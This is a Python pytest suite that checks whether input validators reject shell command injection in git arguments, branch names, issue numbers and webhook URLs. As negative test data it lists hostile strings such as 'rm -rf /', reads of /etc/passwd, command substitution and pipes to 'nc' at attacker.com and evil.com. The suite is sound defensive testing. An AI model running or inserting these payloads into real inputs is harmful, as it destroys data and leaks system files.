"""
Security Tests - Command Injection Attack Prevention

Tests to verify that command injection attacks are properly prevented,
especially in Git operations and shell command execution.
As recommended by Colin (Security Engineer) in the security re-review.
"""
import pytest
from pathlib import Path
from src.utils.path_validator import PathValidator
from src.utils.input_sanitizer import InputSanitizer


@pytest.mark.security
class TestCommandInjectionPrevention:
    """Test suite for command injection attack prevention"""

    def test_semicolon_injection(self):
        """Test that semicolons in git arguments are rejected"""
        dangerous_inputs = [
            "main; rm -rf /",
            "feature/test; cat /etc/passwd",
            "branch; malicious_command",
            "; whoami",
            "valid; invalid"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_ampersand_injection(self):
        """Test that ampersands (background execution) are rejected"""
        dangerous_inputs = [
            "main && malicious",
            "branch & background_task",
            "test && cat /etc/passwd",
            "valid&invalid",
            "branch || alternative"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_pipe_injection(self):
        """Test that pipes are rejected"""
        dangerous_inputs = [
            "main | cat /etc/passwd",
            "branch | nc attacker.com 1234",
            "test | /bin/bash",
            "feature/test | malicious"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_command_substitution_injection(self):
        """Test that command substitution attempts are rejected"""
        dangerous_inputs = [
            "main $(whoami)",
            "branch `cat /etc/passwd`",
            "$(malicious_command)",
            "`whoami`",
            "test$USER",
            "branch$(uname -a)"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_redirection_injection(self):
        """Test that redirection operators are rejected"""
        dangerous_inputs = [
            "main > /tmp/output",
            "branch < /etc/passwd",
            "test >> /var/log/system",
            "feature/test > output.txt",
            "main 2> error.log"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_newline_injection(self):
        """Test that newlines are rejected (multi-command injection)"""
        dangerous_inputs = [
            "main\nrm -rf /",
            "branch\nmalicious",
            "test\r\ncat /etc/passwd",
            "feature/test\nwhoami"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_parentheses_injection(self):
        """Test that parentheses (subshell) are rejected"""
        dangerous_inputs = [
            "main (malicious)",
            "branch(command)",
            "(whoami)",
            "test) (attack",
            "feature/test (subshell)"
        ]

        for dangerous_input in dangerous_inputs:
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_input)

    def test_branch_name_injection(self):
        """Test that branch names are sanitized"""
        dangerous_branch_names = [
            "feature/test; rm -rf /",
            "branch && malicious",
            "test | cat /etc/passwd",
            "main $(whoami)",
            "feature`whoami`",
            "branch > output"
        ]

        for dangerous_branch in dangerous_branch_names:
            with pytest.raises(ValueError, match="Invalid branch name"):
                PathValidator.sanitize_branch_name(dangerous_branch)

    def test_commit_message_injection(self):
        """Test that commit messages are sanitized"""
        # Null bytes should be rejected
        with pytest.raises(ValueError, match="null bytes"):
            InputSanitizer.sanitize_commit_message(
                "Valid message\x00; malicious command"
            )

        # Very long messages should be rejected
        with pytest.raises(ValueError, match="too long"):
            InputSanitizer.sanitize_commit_message("A" * 20000)

    def test_file_pattern_injection(self):
        """Test that file patterns used in git operations are safe"""
        dangerous_patterns = [
            "*.txt; rm -rf /",
            "src/**/*.py && malicious",
            "test.txt | cat",
            "$(whoami)/*.txt",
            "`malicious`/**/*"
        ]

        for dangerous_pattern in dangerous_patterns:
            # Should either reject or sanitize safely
            with pytest.raises(ValueError):
                PathValidator.sanitize_file_pattern(dangerous_pattern)

    def test_git_argument_validation_comprehensive(self):
        """Comprehensive test of git argument validation"""
        # All dangerous shell metacharacters
        dangerous_chars = [';', '&', '|', '$', '`', '>', '<', '\n', '\r', '(', ')']

        for char in dangerous_chars:
            dangerous_arg = f"main{char}malicious"
            with pytest.raises(ValueError, match="Invalid characters"):
                PathValidator.validate_git_argument(dangerous_arg)

    def test_valid_git_arguments_accepted(self):
        """Test that legitimate git arguments are accepted"""
        valid_arguments = [
            "main",
            "feature/my-branch",
            "develop",
            "release/v1.2.3",
            "hotfix/urgent-fix",
            "HEAD",
            "origin/main",
            "refs/heads/feature"
        ]

        for valid_arg in valid_arguments:
            # Should not raise
            result = PathValidator.validate_git_argument(valid_arg)
            assert result == valid_arg

    def test_issue_number_injection(self):
        """Test that issue numbers are sanitized"""
        dangerous_issue_numbers = [
            "001; rm -rf /",
            "123 && malicious",
            "456 | cat /etc/passwd",
            "$(whoami)",
            "`malicious`"
        ]

        for dangerous_issue in dangerous_issue_numbers:
            with pytest.raises(ValueError, match="Invalid issue number"):
                InputSanitizer.sanitize_issue_number(dangerous_issue)

    def test_description_injection(self):
        """Test that descriptions are properly sanitized"""
        dangerous_descriptions = [
            "test; rm -rf /",
            "feature && malicious",
            "fix | cat /etc/passwd"
        ]

        # Sanitize_description should convert these to safe strings
        for dangerous_desc in dangerous_descriptions:
            # Should not raise, but should sanitize
            result = InputSanitizer.sanitize_description(dangerous_desc)
            # Verify no shell metacharacters remain
            assert ';' not in result
            assert '&' not in result
            assert '|' not in result
            assert '$' not in result
            assert '`' not in result

    def test_url_injection_in_webhook(self):
        """Test that URLs for webhooks are properly validated"""
        dangerous_urls = [
            "http://evil.com; rm -rf /",
            "https://example.com && malicious",
            "http://test.com | cat /etc/passwd",
            "file:///etc/passwd",
            "javascript:alert('xss')",
            "http://example.com\nmalicious"
        ]

        for dangerous_url in dangerous_urls:
            with pytest.raises(ValueError):
                InputSanitizer.sanitize_url(dangerous_url)

    def test_combined_injection_attempts(self):
        """Test combinations of injection techniques"""
        combined_attacks = [
            "main; $(whoami)",
            "branch && `cat /etc/passwd`",
            "test | malicious; rm -rf /",
            "feature/$(uname) && attack",
            "`whoami`; cat /etc/passwd | nc evil.com"
        ]

        for attack in combined_attacks:
            with pytest.raises(ValueError):
                PathValidator.validate_git_argument(attack)

    def test_whitespace_injection(self):
        """Test that unusual whitespace doesn't bypass validation"""
        whitespace_attacks = [
            "main\t; rm -rf /",
            "branch \t&& malicious",
            "test\x0b| cat",  # Vertical tab
            "feature\f| attack"  # Form feed
        ]

        for attack in whitespace_attacks:
            with pytest.raises(ValueError):
                PathValidator.validate_git_argument(attack)

    def test_unicode_injection(self):
        """Test that Unicode variations don't bypass validation"""
        # Unicode variants of dangerous characters
        unicode_attacks = [
            "main\uff1b rm -rf /",  # Fullwidth semicolon
            "branch\uff06\uff06 malicious",  # Fullwidth ampersands
        ]

        for attack in unicode_attacks:
            # Should be caught by character validation
            with pytest.raises(ValueError):
                PathValidator.validate_git_argument(attack)

    def test_null_byte_command_injection(self):
        """Test that null bytes can't bypass validation"""
        null_byte_attacks = [
            "safe\x00; rm -rf /",
            "branch\x00 && malicious",
            "test\x00| cat /etc/passwd"
        ]

        for attack in null_byte_attacks:
            with pytest.raises(ValueError):
                PathValidator.validate_git_argument(attack)
